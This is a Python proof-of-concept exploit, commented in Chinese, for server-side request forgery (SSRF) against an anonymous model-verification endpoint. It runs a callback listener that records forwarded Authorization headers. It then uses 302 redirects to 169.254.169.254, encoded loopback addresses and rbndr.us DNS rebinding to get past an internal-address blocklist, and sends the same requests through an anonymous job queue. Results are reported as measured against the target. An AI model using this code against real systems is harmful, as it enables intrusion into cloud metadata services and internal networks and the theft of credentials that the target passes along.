# 匿名 endpoint_url → 服务端请求（server-side request validation）
# 目标接口：POST /api/mzz/verification-models（固定拼 /v1/models，携带调用方 api_key，响应模型列表回显）
# 前置：
#   - 无需登录 / 无 API Key；job_intake.state=open
#   - 一个可从目标服务器侧访问的外部 HTTP 端点（回连 listener，或能回 302 的跳转宿主）
#   - rbndr.us DNS 解析可用（重绑定分支）
# 铁律：执行机不要走 http_proxy（curl --noproxy '*'，requests trust_env=False），否则回连源 IP 与回显判据全失真

import json, threading, http.server, socketserver, sys, time
import requests  # trust_env=False，防本机 http_proxy 污染

ENC = json.JSONEncoder(ensure_ascii=False)

TARGET   = "https://<TARGET>"
OOB_HOST = "<OOB_HOST>"          # 目标必须可达的公网地址
OOB_PORT = 8791
API_KEY  = "sk-test-123"         # 假 key，用于证明它被原样带给任意主机
LOG      = "oob_hits.jsonl"
# 由 path 决定 302 落点：/gself → 本站 /v1/models；/to-169 → 元数据；/to-169x → 不存在路径
REDIRECTS = {
    "/gself":   "http://%s:%d/v1/models" % (OOB_HOST, OOB_PORT),
    "/to-169":  "http://169.254.169.254/latest/meta-data/",
    "/to-169x": "http://%s:%d/mzz-nonexistent-263" % (OOB_HOST, OOB_PORT),
}


class H(http.server.BaseHTTPRequestHandler):
    def _log(self):
        rec = {
            "ts": time.strftime("%Y-%m-%dT%H:%M:%S"),
            "peer": self.client_address[0],
            "method": self.command,
            "path": self.path,
            "headers": {"User-Agent": self.headers.get("User-Agent"),
                        "Authorization": self.headers.get("Authorization")},
        }
        line = ENC.encode(rec)
        with open(LOG, "a") as f:
            f.write(line + "\n")
        sys.stderr.write("[OOB] " + line + "\n")

    def do_GET(self):
        self._log()
        # 302 分支：按路径前缀选落点（含跨主机，服务端不复查 → 黑名单绕过）
        for p, loc in REDIRECTS.items():
            if self.path.startswith(p):
                self.send_response(302)
                self.send_header("Location", loc)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
        # 默认：伪造 OpenAI 兼容 models 列表，证明「回显的就是我给的」
        body = ENC.encode({"object": "list",
                           "data": [{"id": "gpt-4o"}, {"id": "gpt-4o-mini"}]}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    do_POST = do_GET

    def log_message(self, *a):
        pass


def serve():
    socketserver.TCPServer.allow_reuse_address = True
    srv = socketserver.TCPServer(("0.0.0.0", OOB_PORT), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()


def post(endpoint_url, api_key=API_KEY, timeout=30):
    return requests.post(TARGET + "/api/mzz/verification-models",
                         json={"endpoint_url": endpoint_url, "api_key": api_key},
                         timeout=timeout, verify=False, trust_env=False)


# ---------- 1) 最小回显验证：确认 endpoint_url 被服务端真实消费 ----------
# 期望 HTTP 200 且 items[].model_code 为 gpt-4o / gpt-4o-mini（= 我方伪造值）
# 同时 OOB 日志出现 GET /v1/models，UA=python-requests/x.y.z，Authorization: Bearer <API_KEY>

# ---------- 2) 黑名单存在性与负面对照（先拿到拦截文案，后面才不会误判） ----------
def step2_guard_probe():
    for url in ["http://127.0.0.1/", "http://0x7f000001/", "http://2130706433/",
                "http://127.1.nip.io/", "http://169.254.169.254/latest/meta-data/"]:
        r = post(url, timeout=20)
        print("[guard]", url, r.status_code, r.text[:200])
    # 命中拦截：400 {"detail":"验真接口地址不能使用本机、内网或保留地址"}


# ---------- 3) rbndr.us DNS 重绑定：校验时解析公网、拉取时解析内网 ----------
# 本目标实测：http://646464c8.01010101.rbndr.us/latest/meta-data/
#   → 未被「本机、内网或保留地址」拦下，请求进入实际拉取阶段
#   → 100.100.100.200:80 最终 31s 由 Tengine 返回 504（阿里云元数据不可达）
# 通用写法：<hex(公网IP)>.<hex(内网IP)>.rbndr.us，循环 10~20 次等校验阶段命中公网解析
def step3_rebind(port=8080, tries=20):
    url = "http://7f000001.01010101.rbndr.us:%d/" % port
    for i in range(tries):
        r = post(url, timeout=25)
        print("[rebind %02d]" % i, r.status_code, r.text[:200])
        if "未能获取模型列表" in r.text:   # 已真实出站，不是被拦
            return True
        time.sleep(2)
    return False


# ---------- 4) 302 跨主机跳转 → 云元数据面可达（状态码盲 oracle） ----------
# 提交 http://<OOB>/to-169 ，OOB 回 302 Location: http://169.254.169.254/latest/meta-data/
# 实测 target 回 400「...本次未获取到可用的模型列表...」→ 属 2xx 非模型响应类 = 元数据面可达
# 对照 http://<OOB>/to-169x （302 → 不存在路径）→「没有找到请求的接口路径」= 404 类
# 关键结论：跳转后不复查目标是否本机/内网，Location 可指向任意主机

# ---------- 5) 匿名持久队列通道（无需登录，异步发起同样的请求） ----------
def step5_job():
    r = requests.post(TARGET + "/api/mzz/verification-jobs",
                      json={"verification_mode": "quick",
                            "endpoint_url": "http://7f000001.01010101.rbndr.us:8080/",
                            "api_key": API_KEY,
                            "selected_model_codes": ["gpt-4o"]},
                      timeout=30, verify=False, trust_env=False)
    print("[job]", r.status_code, r.text[:400])
    item = r.json().get("item", {})
    print("[job] id=%s user_id=%s access_scope=%s status_token=%s" % (
        item.get("id"), item.get("user_id"),
        item.get("access_scope"), (item.get("status_token") or "")[:8] + "..."))
    tok = item.get("status_token")
    if tok:
        s = requests.post(TARGET + "/api/mzz/verification-jobs/status",
                          json={"status_token": tok}, timeout=20,
                          verify=False, trust_env=False)
        print("[job-status]", s.status_code, s.text[:600])


if __name__ == "__main__":
    serve()
    time.sleep(0.5)
    # step1 / step4 用手工 curl 更直观；此处跑校验探针与 job
    step2_guard_probe()
    step3_rebind()
    step5_job()


# ============================================================
# 判据（缺一不可）
# 1) OOB 侧回连：peer=<目标出口>、method=GET、path=/v1/models、
#    UA=python-requests/x.y.z、Authorization: Bearer <你填的 api_key>。
# 2) target 响应 200 且 items[].model_code 与你伪造的列表逐字一致。
#    只有回连没有 items → 已出站但响应不可解析，SSRF 仍成立；
#    只有 items 没有回连 → 可能是站内缓存/硬编码，别下结论。
#
# 302 跨主机 oracle 读数表（本目标实测）
#   提交 endpoint_url                          → target 响应                      → 判定
#   http://<OOB>/                (200 models)   → 200 items=我方伪造              → 全文回显，SSRF 铁证
#   http://<OOB>/gself           (302 本站)     → 200 items 正常                  → 跟随 3xx，两跳
#   http://<OOB>/to-169          (302 元数据)   → 「本次未获取到可用的模型列表」   → 2xx 类，元数据面可达
#   http://<OOB>/to-169x         (302 404)      → 「没有找到请求的接口路径」       → 404 类，对照
#   直填 169.254.169.254 / 127.0.0.1            → 400「本机、内网或保留地址」      → 黑名单拦截
#
# 失败常见原因
# - 执行机有 http_proxy：拿到代理页假 200/假 000；requests 必须 trust_env=False，curl 加 --noproxy '*'。
# - endpoint_url 必须带 scheme；服务端固定拼 /v1/models，末尾自带路径无效，改路径只能靠 302。
# - rbndr.us 是概率型：单发常失败，必须循环 10~20 次；本机 DoH/缓存抢占时换标签。
# - 302 分支在旧版本记录里曾被判为「只能改路径、到不了内网」——本目标实测**不成立**：
#   Location 可指向任意主机（含 169.254.169.254），跳转后不复查。
# - 「未能获取模型列表。服务商限制了调用额度或请求频率…」= 请求已发出（或上游 429），
#   不是被内网校验拦住；被拦住的是固定文案「验真接口地址不能使用本机、内网或保留地址」。
# - 非模型响应体不回显，只能读状态类；元数据**内容**取不到时，别把 2xx 类当成拿到了数据。
# - 云厂商元数据另写 head（如阿里云 100.100.100.200），rbndr 可过校验但目标侧可能被前置 Tengine 504。